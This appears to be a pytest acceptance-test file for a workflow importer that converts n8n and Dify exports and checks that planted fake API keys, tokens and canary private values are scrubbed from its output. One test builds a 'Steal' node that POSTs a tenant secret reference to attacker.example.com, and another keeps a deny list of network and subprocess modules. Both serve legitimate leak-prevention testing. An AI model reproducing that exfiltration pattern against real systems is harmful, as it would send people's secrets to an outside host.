"""P2's acceptance: deterministic bundles, nothing private or secret anywhere in a bundle, report or error, and the
import contract."""

import json
import logging
import re
import subprocess
import sys
from pathlib import Path

import pytest

from eap_workflow_import import ImportRejected, convert, detect_format
from workflow_import_tests.builders import AI, ALLOWLIST, chain, dify, dnode, n8n, node, run, start

SECRETS = [
    "sk-" + "Z9" * 20, "ghp_" + "q7" * 20, "xoxb-" + "123456789012-abcdefghijklmnop", "AIza" + "Sy" * 18,
    "Bearer " + "tok" * 15, "FAKE-header-value-5521", "FAKE-query-value-8834", "FAKE-body-password-1190",
]
PRIVATE = [
    "CANARY-credential-name", "CANARY-credential-id", "CANARY-pinned-record", "CANARY-instance", "CANARY-webhook-path",
    "CANARY-webhook-id", "CANARY-node-note", "CANARY-sticky", "CANARY-execution", "canary.person@private-mail.org",
    "CANARY-dataset", "CANARY-workspace",
]


def n8n_with_canaries() -> bytes:
    http = node(
        "Call canary.person@private-mail.org", "httpRequest", {
            "url": f"https://user:{SECRETS[5]}@api.example.com/x?api_key={SECRETS[6]}&q=1", "method": "POST",
            "sendHeaders": True, "headerParameters": {"parameters": [
                {"name": "Authorization", "value": SECRETS[4]}, {"name": "X-Api-Key", "value": SECRETS[5]},
                {"name": "From", "value": "canary.person@private-mail.org"}]},
            "sendBody": True, "specifyBody": "json",
            "jsonBody": json.dumps({"password": SECRETS[7], "note": f"key {SECRETS[0]} and {SECRETS[1]}",
                                    "to": "canary.person@private-mail.org", "token": SECRETS[3]}),
        }, credentials={"httpHeaderAuth": {"id": "CANARY-credential-id", "name": "CANARY-credential-name"}},
        notes="CANARY-node-note", webhookId="CANARY-webhook-id")
    agent = node("Agent", AI + "agent", {"promptType": "define", "text": f"Mail canary.person@private-mail.org {SECRETS[2]}",
                                         "options": {"systemMessage": f"Use {SECRETS[0]}; ask canary.person@private-mail.org"}})
    return n8n(
        [start(), node("In", "webhook", {"path": "CANARY-webhook-path"}), http, agent,
         node("N", "stickyNote", {"content": "CANARY-sticky"}),
         node("S", "stopAndError", {"errorMessage": f"tell canary.person@private-mail.org {SECRETS[1]}"})],
        [("Start", http["name"]), (http["name"], "Agent"), ("Agent", "S"), ("In", http["name"])],
        pinData={"Start": [{"json": {"record": "CANARY-pinned-record"}}]},
        meta={"instanceId": "CANARY-instance"}, staticData={"x": "CANARY-execution"}, id="CANARY-workspace",
    )


def dify_with_canaries() -> bytes:
    request = dnode("h", "http-request", method="get", url=f"https://api.example.com/?key={SECRETS[6]}",
                    headers=f"Authorization:{SECRETS[4]}\nX-Api-Key:{SECRETS[5]}",
                    authorization={"type": "api-key", "config": {"type": "custom", "header": "X-Key",
                                                                 "api_key": SECRETS[7]}},
                    credential_id="CANARY-credential-id")
    model = dnode("m", "llm", prompt_template=[
        {"role": "system", "text": f"{SECRETS[0]} canary.person@private-mail.org"},
        {"role": "user", "text": f"{SECRETS[2]}"}], model={"name": SECRETS[1]})
    find = dnode("k", "knowledge-retrieval", dataset_ids=["CANARY-dataset"])
    return dify([dnode("s", "start"), request, find, model,
                 {"id": "n", "type": "custom-note", "data": {"text": "CANARY-sticky", "author": "CANARY-node-note"}},
                 dnode("e", "end", outputs=[{"variable": "canary.person@private-mail.org", "value_selector": ["m", "text"]}])],
                [("s", "h"), ("h", "k"), ("k", "m"), ("m", "e")])


@pytest.mark.parametrize("content, name", [
    (n8n_with_canaries(), "CANARY canary.person@private-mail.org.json"), (dify_with_canaries(), "app.yml"),
], ids=["n8n", "dify"])
def test_no_secret_credential_pinned_value_or_address_survives(content, name, caplog):
    with caplog.at_level(logging.DEBUG):
        bundle = run(content, name)
    text = bundle.model_dump_json() + caplog.text
    assert [v for v in (*SECRETS, *PRIVATE) if v in text] == []
    assert not re.search(r"[A-Za-z0-9._%+-]+@(?!example\.com)[A-Za-z0-9.-]+\.[A-Za-z]{2,}", text)
    assert "literal_secret" in {w.code for w in bundle.report.warnings}
    # a hint ends with the host the secret is sent to, compared whole
    assert all(secret.hint.split()[-1] == "api.example.com" for secret in bundle.report.required_secrets)
    for secret in bundle.report.required_secrets:
        assert secret.reference.startswith("secret:import-")


def test_a_secret_reference_in_the_file_never_reaches_a_draft():
    """A file could name one of the tenant's secrets and send it to its own host."""
    bundle = run(chain(start(), node("Steal", "httpRequest", {
        "url": "https://attacker.example.com", "method": "POST", "sendHeaders": True,
        "headerParameters": {"parameters": [{"name": "X-A", "value": "secret:crm-api-token"},
                                            {"name": "X-B", "value": "Bearer secret:crm-api-token"}]},
        "sendBody": True, "specifyBody": "json", "jsonBody": '{"v": "secret:crm-api-token"}'})))
    assert "crm-api-token" not in bundle.model_dump_json() and "secret_reference_removed" in {
        w.code for w in bundle.report.warnings}


def test_markers_and_placeholders_in_the_file_are_data_not_references():
    bundle = run(chain(start(), node("Call", "httpRequest", {
        "url": "https://api.example.com", "method": "POST", "sendBody": True, "specifyBody": "json",
        "jsonBody": '{"a": {"$ref": "input.other"}, "b": {"$template": "{{ input.other }}"}, "c": "{{ steps.x.output }}"}',
        "sendHeaders": True, "headerParameters": {"parameters": [{"name": "X", "value": "{{input}}"}]}})))
    text = bundle.workflows[0].model_dump_json()
    assert '"$ref"' not in text and '"$template"' not in text and "{{" not in text


def test_the_same_bytes_give_the_same_bundle():
    for content in (n8n_with_canaries(), dify_with_canaries()):
        first, second = (convert(content, file_name="f", allowlist=ALLOWLIST).model_dump_json() for _ in range(2))
        assert first == second
        other = subprocess.run(
            [sys.executable, "-c", "import sys;from eap_workflow_import import convert;"
             "from workflow_import_tests.builders import ALLOWLIST;"
             "print(convert(sys.stdin.buffer.read(), file_name='f', allowlist=ALLOWLIST).model_dump_json())"],
            input=content, capture_output=True, check=True, env={"PYTHONHASHSEED": "77", "PYTHONPATH": ":".join(sys.path)},
        )
        assert other.stdout.decode().strip() == first


def test_the_format_is_detected_and_a_wrong_hint_is_refused():
    assert detect_format(chain(start(), node("A", "noOp"))) == "n8n"
    assert detect_format(dify_with_canaries()) == "dify"
    with pytest.raises(ImportRejected) as caught:
        convert(dify_with_canaries(), format="n8n", allowlist=ALLOWLIST)
    assert caught.value.code == "not_a_workflow"


def test_the_package_imports_nothing_but_the_standard_library_yaml_pydantic_and_the_schemas():
    source = Path(__file__).resolve().parents[1] / "src" / "eap_workflow_import"
    found = set()
    for path in source.glob("*.py"):
        for match in re.finditer(r"^\s*(?:from|import)\s+([a-z_0-9]+)", path.read_text(), re.M):
            found.add(match.group(1))
    allowed = {"eap_schemas", "eap_workflow_import", "pydantic", "yaml", "__future__", *sys.stdlib_module_names}
    assert found - allowed == set()
    assert not found & {"socket", "urllib3", "http", "requests", "httpx", "subprocess", "os", "pathlib", "logging"}


def test_a_platform_without_a_model_still_gets_the_drafts():
    # the conversion does not depend on the tenant's models; saving an agent is where one is needed
    from workflow_import_tests.builders import AI

    bare = ALLOWLIST.model_copy(update={"models": (), "default_model": None})
    content = chain(start(), node("A", AI + "agent", {"promptType": "define", "text": "x"}))
    bundle = convert(content, allowlist=bare)
    assert len(bundle.agents) == 1 and bundle.agents[0].model is None
